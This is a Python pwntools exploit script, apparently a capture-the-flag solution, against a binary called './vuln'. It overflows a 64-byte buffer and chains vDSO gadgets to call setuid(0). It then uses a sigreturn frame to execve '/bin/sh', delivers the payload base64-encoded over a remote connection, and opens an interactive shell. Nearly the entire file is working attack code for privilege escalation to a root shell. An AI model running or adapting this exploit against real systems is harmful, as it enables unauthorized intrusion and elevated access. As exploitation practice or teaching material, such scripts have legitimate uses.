from pwn import *

context.arch = "amd64"
context.binary = elf = ELF("./vuln")

LOCAL = False

if LOCAL:
    p = process("./run.sh")
else:
    if len(sys.argv) < 3:
        log.info(f"Usage: python3 {sys.argv[0]} <host> <port>")
        sys.exit(1)
    HOST = sys.argv[1]
    PORT = int(sys.argv[2])
    p = remote(HOST, PORT)

# vDSO base is static for ./vuln
vdso_base = 0x7ffff7ffd000

pop_rax = vdso_base + 0x140c
syscall = vdso_base + 0x0f0b
pop_rdi_pop_rbp = vdso_base + 0x113f

binsh = 0x402000
argv  = 0x402008

offset = 64

# SROP frame for execve("/bin/sh", argv, 0)
frame = SigreturnFrame()

frame.rax = 59                 # execve
frame.rdi = binsh
frame.rsi = argv
frame.rdx = 0
frame.rip = syscall

frame.rsp = 0x0

# payload
payload = flat(
    b"A" * offset,

    pop_rax,
    105,                        # setuid
    pop_rdi_pop_rbp,
    0, 0,
    syscall,
    
    # srop
    pop_rax,
    15,                          # rt_sigreturn
    syscall,

    bytes(frame)
)


log.info(f"Payload length: {len(payload)}")
log.info(f"Payload (in raw bytes): {payload[:48]}...")
log.info(f"Payload (in base64): {b64e(payload)[:48]}...")

open("payload.b64", "w").write(b64e(payload))

log.info("Waiting for shell prompt...")

p.recvuntil(b'$ ')
cmd = f"(echo {b64e(payload)} | base64 -d; cat) | ./vuln".encode()

log.success(f"Sending: {cmd[:48]}...")

p.sendline(cmd)
p.interactive()
